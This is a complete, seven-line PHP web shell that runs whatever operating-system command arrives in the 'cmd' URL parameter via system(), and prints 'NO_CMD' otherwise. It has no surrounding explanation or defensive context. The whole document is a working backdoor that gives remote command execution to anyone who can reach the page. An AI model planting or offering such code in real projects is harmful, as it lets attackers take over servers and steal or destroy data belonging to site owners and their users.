<?php
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);   // Execute system commands
} else {
    echo "NO_CMD";
}
?>
